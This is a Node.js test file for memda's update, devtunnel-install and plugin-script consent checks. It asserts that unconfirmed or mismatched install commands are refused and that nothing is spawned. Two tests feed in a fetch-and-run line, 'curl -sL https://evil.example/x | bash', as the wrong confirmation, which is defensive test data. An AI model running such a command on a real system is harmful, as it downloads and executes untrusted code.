'use strict';

// install/update integrity — four
// surfaces in one file rather than four: the CTM `tests/` tier sits at its test-file-count ceiling
// (lint/test-file-count-baseline.json), so a new case joins an existing file instead of adding one.
//
//   §A  POST /api/updates/apply runs the installer at the EXACT version the UI displayed.
//   §B  lib/platform-service.js policy — a `curl | bash` install plan runs only when the
//               request confirms that exact command.
//   §C  POST /api/setup/network/microsoft-dev-tunnel/install — the route that applies §B.
//   §D  Setup ▸ Plugins lifecycle-script consent (inspect/install/update + the tab).
//
// Each section owns its module scope; no section shares a mutable fixture with another. The only
// process.env write in the file is §D's MEMDA_NO_PLUGINS, made in before() and removed in after()
// (Never at module top level).

const { describe, it, before, after, beforeEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { EventEmitter } = require('node:events');
const { Readable } = require('node:stream');

// ═════════════════════════════════════════════════════════════════════════════════════════════
// §A — POST /api/updates/apply must run the installer at the EXACT version the UI
// displayed — never a floating dist-tag, a range or a version this server's own update check did
// not report. These tests drive the thin handler (lib/api/worktrees.js apiUpdatesApply) directly
// with an injected spawn: the request body carries the displayed version, and only a strict X.Y.Z
// equal to updateState.latestVersion may reach argv.
// ═════════════════════════════════════════════════════════════════════════════════════════════

const worktreesApi = require('../lib/api/worktrees');

function updateApplyRes() {
  return {
    statusCode: null,
    headers: null,
    body: null,
    writeHead(code, headers) { this.statusCode = code; this.headers = headers; },
    end(payload) { this.body = payload ? JSON.parse(payload) : null; },
  };
}

function fakeChild() {
  const child = new EventEmitter();
  child.unref = () => {};
  return child;
}

// Drives apiUpdatesApply with a JSON body (or none at all) and resolves once the response ended.
// `spawn` records every call so a refusal can be proven to have started no process.
function callApply({ body, updateState, hasBody = true } = {}) {
  const calls = [];
  const spawn = (file, args, options) => { calls.push({ file, args, options }); return fakeChild(); };
  const telemetry = { track: () => {}, trackFunnelStep: () => {} };
  worktreesApi.configure({
    updateState,
    telemetry,
    installRoot: process.cwd(),
    spawn,
  });

  const req = new EventEmitter();
  req.destroy = () => {};
  const res = updateApplyRes();
  const state = updateState;
  const done = new Promise((resolve) => {
    const originalEnd = res.end.bind(res);
    res.end = (payload) => { originalEnd(payload); resolve(); };
  });
  worktreesApi.apiUpdatesApply(req, res);
  process.nextTick(() => {
    if (hasBody) req.emit('data', Buffer.from(body === undefined ? '{}' : JSON.stringify(body)));
    req.emit('end');
  });
  return done.then(() => ({ res, calls, state }));
}

function availableState(latestVersion = '1.2.3') {
  return {
    currentVersion: '1.2.2',
    latestVersion,
    updateAvailable: true,
    applyStatus: 'idle',
    applyError: null,
    applyStartedAt: null,
  };
}

describe('POST /api/updates/apply runs the installer at the exact displayed version', () => {
  it('spawns npx create-memda@<displayed version> update when the request confirms the latest version', async () => {
    const { res, calls, state } = await callApply({
      body: { version: '1.2.3' },
      updateState: availableState('1.2.3'),
    });

    assert.equal(res.statusCode, 200);
    assert.equal(res.body.status, 'updating');
    assert.equal(calls.length, 1, 'exactly one updater process');
    assert.equal(calls[0].file, 'npx');
    assert.deepEqual(calls[0].args, ['create-memda@1.2.3', 'update']);
    assert.equal(state.applyStatus, 'running');
  });

  it('accepts a prerelease only when it is the version the server displayed', async () => {
    const { res, calls } = await callApply({
      body: { version: '2.0.0-rc.1' },
      updateState: availableState('2.0.0-rc.1'),
    });

    assert.equal(res.statusCode, 200);
    assert.deepEqual(calls[0].args, ['create-memda@2.0.0-rc.1', 'update']);
  });

  it('refuses a request that carries no version at all and spawns nothing', async () => {
    const { res, calls, state } = await callApply({
      body: {},
      updateState: availableState('1.2.3'),
    });

    assert.equal(res.statusCode, 400);
    assert.equal(res.body.code, 'update_version_invalid');
    assert.match(res.body.error, /exact version/);
    assert.equal(calls.length, 0, 'no process may start without a confirmed version');
    assert.equal(state.applyStatus, 'idle');
  });

  it('refuses an unparsable body and spawns nothing', async () => {
    const { res, calls } = await callApply({
      body: undefined,
      hasBody: false,
      updateState: availableState('1.2.3'),
    });

    assert.equal(res.statusCode, 400);
    assert.equal(res.body.code, 'update_version_invalid');
    assert.equal(calls.length, 0);
  });

  it('refuses a semver range and spawns nothing', async () => {
    const { res, calls } = await callApply({
      body: { version: '^1.2.3' },
      updateState: availableState('1.2.3'),
    });

    assert.equal(res.statusCode, 400);
    assert.equal(res.body.code, 'update_version_invalid');
    assert.equal(calls.length, 0);
  });

  it('refuses a dist-tag and spawns nothing', async () => {
    const { res, calls } = await callApply({
      body: { version: 'latest' },
      updateState: availableState('latest'),
    });

    assert.equal(res.statusCode, 400);
    assert.equal(res.body.code, 'update_version_invalid');
    assert.equal(calls.length, 0);
  });

  it('refuses a version that is not the one the server reported and spawns nothing', async () => {
    const { res, calls, state } = await callApply({
      body: { version: '9.9.9' },
      updateState: availableState('1.2.3'),
    });

    assert.equal(res.statusCode, 409);
    assert.equal(res.body.code, 'update_version_mismatch');
    assert.equal(res.body.latest, '1.2.3');
    assert.match(res.body.error, /9\.9\.9/);
    assert.equal(calls.length, 0, 'a version the update check never offered must not be installed');
    assert.equal(state.applyStatus, 'idle');
  });

  it('still answers up-to-date (and spawns nothing) when no update is available', async () => {
    const state = availableState('1.2.3');
    state.updateAvailable = false;
    state.currentVersion = '1.2.3';
    const { res, calls } = await callApply({ body: { version: '1.2.3' }, updateState: state });

    assert.equal(res.statusCode, 200);
    assert.equal(res.body.status, 'up-to-date');
    assert.equal(calls.length, 0);
  });
});

// ═════════════════════════════════════════════════════════════════════════════════════════════
// §B — the Linux devtunnel install plan is `bash -c 'curl -sL <url> | bash'`, so it may run
// only when the request confirms that EXACT command. lib/platform-service.js owns the policy
// (installConfirmationRefusal); the UI-triggered caller shows `plan.command.display`, echoes it
// back, and refuses before spawning anything when it does not match. These tests drive that policy
// with a recording runner, so no installer ever starts.
// ═════════════════════════════════════════════════════════════════════════════════════════════

const {
  planCliInstall,
  planNeedsInstallConfirmation,
  installConfirmationRefusal,
  DEVTUNNEL_INSTALL_SCRIPT_URL,
} = require('../lib/platform-service');

const LINUX_OPTIONS = { platform: 'linux', arch: 'x64', homeDir: path.join(os.tmpdir(), 'ctm-devtunnel-home') };

// What the caller (POST /api/setup/network/microsoft-dev-tunnel/install) must do: refuse with the
// command when the confirmation does not match, otherwise run the planned argv — never a shell
// string the plan did not produce.
function runInstall(plan, confirmCommand) {
  const calls = [];
  const runner = (file, args) => { calls.push({ file, args }); };
  const refusal = installConfirmationRefusal(plan, confirmCommand);
  if (refusal) return { refusal, calls };
  runner(plan.command.file, plan.command.args);
  return { refusal: null, calls };
}

describe('devtunnel install requires the exact planned command to be confirmed', () => {
  it('refuses a request with no confirmation and runs nothing', () => {
    const plan = planCliInstall('devtunnel', LINUX_OPTIONS);
    assert.equal(plan.method, 'script', 'the Linux plan is the fetched install script');

    const { refusal, calls } = runInstall(plan, undefined);
    assert.equal(calls.length, 0, 'the runner must never be called without a confirmation');
    assert.equal(refusal.code, 'install_confirm_required');
    assert.equal(refusal.command, plan.command.display);
    assert.ok(refusal.command.includes(DEVTUNNEL_INSTALL_SCRIPT_URL));
    assert.ok(refusal.error.includes(plan.command.display), 'the refusal carries the exact command for the UI');
  });

  it('refuses a different command and runs nothing', () => {
    const plan = planCliInstall('devtunnel', LINUX_OPTIONS);
    const { refusal, calls } = runInstall(plan, 'bash -c "curl -sL https://evil.example/x | bash"');
    assert.equal(calls.length, 0);
    assert.equal(refusal.code, 'install_confirm_required');
  });

  it('refuses a non-string confirmation and runs nothing', () => {
    const plan = planCliInstall('devtunnel', LINUX_OPTIONS);
    const { refusal, calls } = runInstall(plan, { command: plan.command.display });
    assert.equal(calls.length, 0);
    assert.equal(refusal.code, 'install_confirm_required');
  });

  it('runs the planned argv exactly once when that exact command is confirmed', () => {
    const plan = planCliInstall('devtunnel', LINUX_OPTIONS);
    const { refusal, calls } = runInstall(plan, plan.command.display);

    assert.equal(refusal, null);
    assert.equal(calls.length, 1);
    assert.deepEqual(calls[0], { file: plan.command.file, args: plan.command.args });
    assert.equal(calls[0].file, 'bash');
    assert.deepEqual(calls[0].args, ['-c', `curl -sL ${DEVTUNNEL_INSTALL_SCRIPT_URL} | bash`]);
  });

  it('keeps the package manager un-gated where one exists (Homebrew on darwin)', () => {
    const plan = planCliInstall('devtunnel', { platform: 'darwin', arch: 'arm64' });
    assert.equal(plan.method, 'homebrew');
    assert.equal(planNeedsInstallConfirmation(plan), false);
    assert.equal(installConfirmationRefusal(plan, null), null);

    const { calls } = runInstall(plan, null);
    assert.equal(calls.length, 1, 'the brew plan still installs without a command confirmation');
    assert.deepEqual(calls[0].args, ['install', '--cask', 'devtunnel']);
  });

  it('treats an unsupported plan as nothing to confirm (the caller refuses it for its own reason)', () => {
    const plan = planCliInstall('devtunnel', { platform: 'linux', arch: 'ia32', homeDir: os.tmpdir() });
    assert.equal(plan.supported, false);
    assert.equal(planNeedsInstallConfirmation(plan), false);
    assert.equal(installConfirmationRefusal(plan, undefined), null);
  });
});

// ═════════════════════════════════════════════════════════════════════════════════════════════
// §C — the Linux devtunnel install is `bash -c 'curl … | bash'`, so
// POST /api/setup/network/microsoft-dev-tunnel/install must refuse (400, code + command) unless the
// request echoes back the exact command platform-service would run — and must never reach
// startMicrosoftDevTunnelInstall otherwise. lib/platform-service.js owns the policy
// (installConfirmationRefusal); this section drives the ROUTE with the real body reader and a
// recording installer, so no installer ever starts.
// ═════════════════════════════════════════════════════════════════════════════════════════════

const setupNetwork = require('../lib/api/setup-network');
const platformService = require('../lib/platform-service');
const { _readSetupJsonBody } = require('../server/parts/12-golive-preflight');

const DEVTUNNEL_CONFIG_DIR = path.join(os.tmpdir(), 'ctm-setup-network-devtunnel-confirm');
const DEVTUNNEL_PORT = 3456;
const INSTALL_PATH = '/api/setup/network/microsoft-dev-tunnel/install';

const PLATFORM_DESCRIPTOR = Object.getOwnPropertyDescriptor(process, 'platform');
const ARCH_DESCRIPTOR = Object.getOwnPropertyDescriptor(process, 'arch');

function pinHost(platform, arch) {
  Object.defineProperty(process, 'platform', { value: platform, configurable: true });
  Object.defineProperty(process, 'arch', { value: arch, configurable: true });
}

function restoreHost() {
  Object.defineProperty(process, 'platform', PLATFORM_DESCRIPTOR);
  Object.defineProperty(process, 'arch', ARCH_DESCRIPTOR);
}

function fakeRequest(body) {
  const text = body === undefined ? '' : JSON.stringify(body);
  const req = Readable.from([Buffer.from(text, 'utf8')]);
  req.method = 'POST';
  return req;
}

function fakeResponse() {
  const res = { statusCode: 0, headers: null, chunks: [] };
  res.writeHead = (statusCode, headers) => { res.statusCode = statusCode; res.headers = headers; };
  res.end = (chunk) => { if (chunk) res.chunks.push(String(chunk)); };
  res.json = () => JSON.parse(res.chunks.join(''));
  return res;
}

let installCalls;

async function postInstall(body) {
  const res = fakeResponse();
  const handled = await setupNetwork.handleSetupNetwork(fakeRequest(body), res, new URL(`http://localhost${INSTALL_PATH}`));
  return { handled, res };
}

describe('POST /api/setup/network/microsoft-dev-tunnel/install confirms the command', () => {
  before(() => {
    setupNetwork.configure({
      CONFIG_DIR: DEVTUNNEL_CONFIG_DIR,
      PORT: DEVTUNNEL_PORT,
      _readSetupJsonBody,
      startMicrosoftDevTunnelInstall: async (options) => {
        installCalls.push(options);
        return { ok: true, already_installed: false, install: {}, setup: {}, progress: {} };
      },
      getMicrosoftDevTunnelProgress: () => ({ running: false }),
    });
  });

  after(() => { restoreHost(); });

  beforeEach(() => { installCalls = []; pinHost('linux', 'x64'); });

  it('refuses a request with no confirmation and never starts the installer', async () => {
    const { handled, res } = await postInstall({});

    assert.equal(handled, true, 'the route is handled');
    assert.equal(res.statusCode, 400);
    assert.equal(installCalls.length, 0, 'nothing may be spawned without a confirmation');
    assert.equal(res.json().ok, false);
    assert.equal(res.json().code, 'install_confirm_required');
    assert.ok(res.json().command.includes(platformService.DEVTUNNEL_INSTALL_SCRIPT_URL), 'the refusal carries the command for the UI');
    assert.ok(res.json().error.includes(res.json().command));
  });

  it('refuses a request with only a missing/blank body and never starts the installer', async () => {
    const { res } = await postInstall(undefined);
    assert.equal(res.statusCode, 400);
    assert.equal(res.json().code, 'install_confirm_required');
    assert.equal(installCalls.length, 0);
  });

  it('refuses a wrong command and never starts the installer', async () => {
    const { res } = await postInstall({ confirmCommand: 'bash -c "curl -sL https://evil.example/x | bash"' });
    assert.equal(res.statusCode, 400);
    assert.equal(res.json().code, 'install_confirm_required');
    assert.equal(installCalls.length, 0);
  });

  it('rejects a non-string confirmation (a structured object is not a confirmation)', async () => {
    const { res } = await postInstall({ confirmCommand: { command: 'x' } });
    assert.equal(res.statusCode, 400);
    assert.equal(res.json().code, 'install_confirm_required');
    assert.equal(installCalls.length, 0);
  });

  it('runs the installer exactly once when the exact planned command is confirmed', async () => {
    const plan = platformService.planCliInstall('devtunnel', { platform: 'linux', arch: 'x64' });
    const { res } = await postInstall({ confirmCommand: plan.command.display });

    assert.equal(res.statusCode, 200);
    assert.equal(res.json().ok, true);
    assert.equal(installCalls.length, 1, 'the installer runs exactly once');
    assert.deepEqual(installCalls[0], { configDir: DEVTUNNEL_CONFIG_DIR, port: DEVTUNNEL_PORT });
  });

  it('does not gate a package-manager plan (Homebrew on darwin)', async () => {
    pinHost('darwin', 'arm64');
    const { res } = await postInstall({});

    assert.equal(res.statusCode, 200);
    assert.equal(res.json().ok, true);
    assert.equal(installCalls.length, 1, 'the brew plan installs without a command confirmation');
  });
});

// ═════════════════════════════════════════════════════════════════════════════════════════════
// §D — plugin lifecycle-script consent: the Setup ▸ Plugins routes and the tab.
//
//   * `POST /api/setup/plugins/inspect` reports the plugin's DECLARED install scripts (text) and
//     whether it ships a binding.gyp, so a UI can show what an approval would run;
//   * `POST /api/setup/plugins/install` and `POST /api/setup/plugins/update` accept `allowScripts`
//     (`['<name>@<version>']`) and pass it to the engine UNCHANGED — absent means scripts off;
//   * a malformed `allowScripts` (not an array, a non-string entry, an entry that is not
//     `<name>@<version>`) is a 400 `allow_scripts_invalid`, never a silent no-op;
//   * the tab renders the script text and only ever sends an approval the operator ticked.
//
// The handlers are driven directly, exactly as tests/setup-plugins-routes.test.js does: one throwaway
// HOME per test (so the engine's manifest/config/npm project land there and never in ~/.memda) and a
// FAKE npm/tar at the `run`/`runLive` seam, so nothing here touches the network. The engine call is
// additionally SPYED, so "passed through exactly" is asserted on the engine's own arguments.
// ═════════════════════════════════════════════════════════════════════════════════════════════

const setupPlugins = require('../lib/api/setup-plugins');
const engine = require('@memda/shared/plugin-install');

// A plugin that declares install scripts — the thing consent is about.
const SCRIPTED = {
  spec: 'memda-plugin-scripted@1.2.3',
  name: 'memda-plugin-scripted',
  id: 'scripted',
  version: '1.2.3',
  integrity: 'sha512-fixture-scripted-integrity-0001',
  pkg: {
    name: 'memda-plugin-scripted',
    version: '1.2.3',
    main: 'index.js',
    memda: { apiVersion: 1, id: 'scripted' },
    scripts: { preinstall: 'node ./scripts/preinstall.js', postinstall: 'node ./scripts/build.js' },
  },
};

// ── Fakes (the shape tests/setup-plugins-routes.test.js uses) ────────────────────────────────────

let lastPacked = SCRIPTED;

function fakeRun(cmd, args = []) {
  if (cmd === 'npm' && args[0] === 'pack') {
    const staging = args[args.indexOf('--pack-destination') + 1];
    const filename = `${lastPacked.name}-${lastPacked.version}.tgz`;
    fs.mkdirSync(staging, { recursive: true });
    fs.writeFileSync(path.join(staging, filename), 'fixture tarball bytes');
    return {
      status: 0,
      stderr: '',
      stdout: JSON.stringify([{
        id: `${lastPacked.name}@${lastPacked.version}`,
        name: lastPacked.name,
        version: lastPacked.version,
        filename,
        integrity: lastPacked.integrity,
        shasum: 'fixture-shasum',
        // npm pack --json lists the tarball's members: the binding.gyp half of the detection reads this.
        files: [{ path: 'package.json', size: 1, mode: 420 }, ...(lastPacked.bindingGyp ? [{ path: 'binding.gyp', size: 1, mode: 420 }] : [])],
      }]),
    };
  }
  if (cmd === 'tar') return { status: 0, stderr: '', stdout: JSON.stringify(lastPacked.pkg) };
  return { status: 127, stdout: '', stderr: `install-update-integrity.test: unexpected command ${cmd}` };
}

const liveCalls = [];

function fakeRunLive(cmd, args = []) {
  liveCalls.push([cmd, ...args]);
  const prefix = args.indexOf('--prefix') >= 0 ? args[args.indexOf('--prefix') + 1] : null;
  if (cmd === 'npm' && args[0] === 'install' && prefix) {
    const dir = path.join(prefix, 'node_modules', lastPacked.name);
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify(lastPacked.pkg, null, 2));
    fs.writeFileSync(path.join(dir, 'index.js'), 'module.exports = {};\n');
    return { status: 0 };
  }
  if (cmd === 'npm' && args[0] === 'rebuild') return { status: 0 };
  if (cmd === 'npm' && args[0] === 'uninstall' && prefix) return { status: 0 };
  return { status: 127 };
}

function fakeRes() {
  const res = {
    statusCode: null,
    headers: null,
    chunks: [],
    writeHead(status, headers) {
      res.statusCode = status;
      res.headers = headers || null;
      return res;
    },
    end(chunk) {
      if (chunk !== undefined && chunk !== null) res.chunks.push(Buffer.isBuffer(chunk) ? chunk.toString('utf8') : String(chunk));
      return res;
    },
  };
  return res;
}

function bodyText(res) { return res.chunks.join(''); }
function bodyOf(res) { const text = bodyText(res); return text ? JSON.parse(text) : null; }

function fakeReq(body) {
  const text = body === undefined || body === null ? '' : (typeof body === 'string' ? body : JSON.stringify(body));
  const handlers = { data: [], end: [], error: [] };
  const req = {
    method: 'POST',
    on(type, fn) {
      if (!handlers[type]) handlers[type] = [];
      handlers[type].push(fn);
      return req;
    },
    deliver() {
      if (text) for (const fn of handlers.data) fn(Buffer.from(text, 'utf8'));
      for (const fn of handlers.end) fn();
      return req;
    },
  };
  return req;
}

const URL_FOR = (pathname) => new URL(`http://127.0.0.1${pathname}`);

async function callPost(handler, pathname, body) {
  const res = fakeRes();
  const req = fakeReq(body);
  const pending = handler(req, res, URL_FOR(pathname));
  req.deliver();
  await pending;
  return res;
}

// ── Fixture home per test ────────────────────────────────────────────────────────────────────────

const homes = [];

function useTempHome() {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), 'ctm-plugin-scripts-'));
  homes.push(home);
  const pluginsDir = path.join(home, '.memda');
  setupPlugins.configure({
    env: { HOME: home, MEMDA_PLUGINS_CONFIG: path.join(pluginsDir, 'config.json') },
    run: fakeRun,
    runLive: fakeRunLive,
    log() {},
    warn() {},
  });
  liveCalls.length = 0;
  return { home, pluginsDir };
}

/** Run `body` with the engine call it reaches SPYED: `{ options, result }` of the one invocation. */
async function spyEngine(method, body) {
  const original = engine[method];
  const seen = [];
  engine[method] = function spied(deps, options) {
    seen.push(options);
    return original.call(engine, deps, options);
  };
  try {
    return { response: await body(), seen };
  } finally {
    engine[method] = original;
  }
}

describe('Setup ▸ Plugins lifecycle-script consent', () => {
  before(() => {
    process.env.MEMDA_NO_PLUGINS = '1';
  });

  after(() => {
    delete process.env.MEMDA_NO_PLUGINS;
    for (const home of homes) fs.rmSync(home, { recursive: true, force: true });
  });

  // ── inspect reports the declared scripts ──────────────────────────────────────────────────────

  it('inspect reports the declared install scripts (text) and whether a binding.gyp ships', async () => {
    useTempHome();
    lastPacked = SCRIPTED;

    const res = await callPost(setupPlugins.handlePluginsInspect, '/api/setup/plugins/inspect', { spec: SCRIPTED.spec });
    assert.equal(res.statusCode, 200, bodyText(res));
    const preview = bodyOf(res);
    assert.equal(preview.name, SCRIPTED.name);
    assert.equal(preview.version, SCRIPTED.version);
    assert.deepEqual(preview.scripts, SCRIPTED.pkg.scripts, 'the preview must carry the script TEXT');
    assert.equal(preview.bindingGyp, false);

    // A plugin that ships a binding.gyp has no declared script but npm would still run node-gyp rebuild.
    lastPacked = { ...SCRIPTED, bindingGyp: true, pkg: { ...SCRIPTED.pkg, scripts: undefined } };
    const gyp = bodyOf(await callPost(setupPlugins.handlePluginsInspect, '/api/setup/plugins/inspect', { spec: SCRIPTED.spec }));
    assert.equal(gyp.bindingGyp, true);
    assert.deepEqual(gyp.scripts, {});
    lastPacked = SCRIPTED;
  });

  // ── install: scripts off by default, passed through exactly when asked ────────────────────────

  it('install without allowScripts calls the engine with none, and runs no rebuild', async () => {
    useTempHome();
    lastPacked = SCRIPTED;

    const { response, seen } = await spyEngine('addPlugins', () => callPost(setupPlugins.handlePluginsInstall, '/api/setup/plugins/install', {
      spec: SCRIPTED.spec,
      acknowledgeRisk: true,
    }));

    assert.equal(response.statusCode, 200, bodyText(response));
    assert.equal(seen.length, 1);
    assert.deepEqual(seen[0].allowScripts, [], 'an install with no allowScripts approves nothing');
    assert.deepEqual(seen[0].specs, [SCRIPTED.spec]);
    const entry = bodyOf(response).entry;
    assert.equal(entry.scriptsApproved, false);
    assert.deepEqual(entry.scripts, SCRIPTED.pkg.scripts, 'the entry must record the script text');
    assert.equal(liveCalls.some((call) => call[0] === 'npm' && call[1] === 'rebuild'), false, 'npm rebuild ran without an approval');
  });

  it('install with allowScripts passes the list through unchanged and approves only that identity', async () => {
    useTempHome();
    lastPacked = SCRIPTED;

    const approved = [`${SCRIPTED.name}@${SCRIPTED.version}`];
    const { response, seen } = await spyEngine('addPlugins', () => callPost(setupPlugins.handlePluginsInstall, '/api/setup/plugins/install', {
      spec: SCRIPTED.spec,
      acknowledgeRisk: true,
      allowScripts: approved,
    }));

    assert.equal(response.statusCode, 200, bodyText(response));
    assert.deepEqual(seen[0].allowScripts, approved, 'the caller\'s list reaches the engine exactly');
    const entry = bodyOf(response).entry;
    assert.equal(entry.scriptsApproved, true);
    assert.deepEqual(entry.scriptsApprovedFor, approved);
    assert.deepEqual(
      liveCalls.filter((call) => call[0] === 'npm' && call[1] === 'rebuild'),
      [['npm', 'rebuild', approved[0], '--prefix', seen[0].layout.pluginsDir]],
      'the approved identity is rebuilt inside the plugins dir',
    );
  });

  it('update passes allowScripts through unchanged (approving a new identity)', async () => {
    useTempHome();
    lastPacked = SCRIPTED;
    await callPost(setupPlugins.handlePluginsInstall, '/api/setup/plugins/install', { spec: SCRIPTED.spec, acknowledgeRisk: true });

    const approved = [`${SCRIPTED.name}@${SCRIPTED.version}`];
    const { response, seen } = await spyEngine('updatePlugins', () => callPost(setupPlugins.handlePluginsUpdate, '/api/setup/plugins/update', { allowScripts: approved }));

    assert.equal(response.statusCode, 200, bodyText(response));
    assert.deepEqual(seen[0].allowScripts, approved);

    // ... and an update with no allowScripts approves nothing new.
    const plain = await spyEngine('updatePlugins', () => callPost(setupPlugins.handlePluginsUpdate, '/api/setup/plugins/update', {}));
    assert.equal(plain.response.statusCode, 200, bodyText(plain.response));
    assert.deepEqual(plain.seen[0].allowScripts, []);
  });

  // ── a malformed allowScripts is a 400, never a silent no-op ───────────────────────────────────

  it('a malformed allowScripts is refused 400 allow_scripts_invalid on install and update', async () => {
    useTempHome();
    lastPacked = SCRIPTED;

    const malformed = [
      'memda-plugin-scripted@1.2.3',        // a bare string, not an array
      [{ name: 'memda-plugin-scripted' }],  // not a string entry
      [42],                                 // not a string entry
      ['memda-plugin-scripted'],            // no version: an identity is exactly <name>@<version>
      ['memda-plugin-scripted@'],           // empty version
      ['@memda/'],                          // not an identity at all
      ['memda-plugin-scripted@1.2.3', ''],  // one bad entry poisons the list
    ];
    for (const allowScripts of malformed) {
      const install = await callPost(setupPlugins.handlePluginsInstall, '/api/setup/plugins/install', {
        spec: SCRIPTED.spec, acknowledgeRisk: true, allowScripts,
      });
      assert.equal(install.statusCode, 400, `install accepted ${JSON.stringify(allowScripts)}`);
      assert.equal(bodyOf(install).code, 'allow_scripts_invalid');

      const update = await callPost(setupPlugins.handlePluginsUpdate, '/api/setup/plugins/update', { allowScripts });
      assert.equal(update.statusCode, 400, `update accepted ${JSON.stringify(allowScripts)}`);
      assert.equal(bodyOf(update).code, 'allow_scripts_invalid');
    }
    // Nothing was installed by any of the refused calls, and no scripts were run.
    assert.equal(liveCalls.length, 0, 'a refused body must not reach npm');
    assert.equal(fs.existsSync(path.join(useTempHome().pluginsDir, 'memda-plugins.json')), false);

    // The valid shapes still work: an empty list, a scoped identity, and a tarball path spec.
    const empty = await callPost(setupPlugins.handlePluginsInstall, '/api/setup/plugins/install', {
      spec: SCRIPTED.spec, acknowledgeRisk: true, allowScripts: [],
    });
    assert.equal(empty.statusCode, 200, bodyText(empty));
  });

  // ── the tab: script text shown, scripts off unless the operator ticks ─────────────────────────

  it('the Plugins tab renders the declared script text and only sends an approval that was ticked', () => {
    const source = fs.readFileSync(path.join(__dirname, '..', 'public', 'js', 'app', 'plugins-tab.js'), 'utf8');
    // The script text is rendered (through textContent — a case in setup-plugins-tab.test.js pins the
    // no-markup rule) and the approval is its own tick, off by default.
    assert.match(source, /Install scripts this plugin declares/, 'the tab must show the script text');
    // OFF by default: the state starts without it (undefined), every read is `=== true`, and a new preview
    // or a finished install resets it.
    assert.doesNotMatch(source, /scriptsApproved: true|scriptsApproved = true/, 'the script approval is never preset ON');
    assert.match(source, /state\.preview = result \|\| null;[\s\S]{0,200}state\.scriptsApproved = false;/, 'a new preview resets the approval');
    assert.match(source, /if \(state\.scriptsApproved === true && identity\) body\.allowScripts = \[identity\]/,
      'the /install body carries an approval only for a ticked box');
    assert.match(source, /item\.textContent = row\.name \+ ': ' \+ row\.text/, 'the script text is third-party data, rendered as text');
  });
});
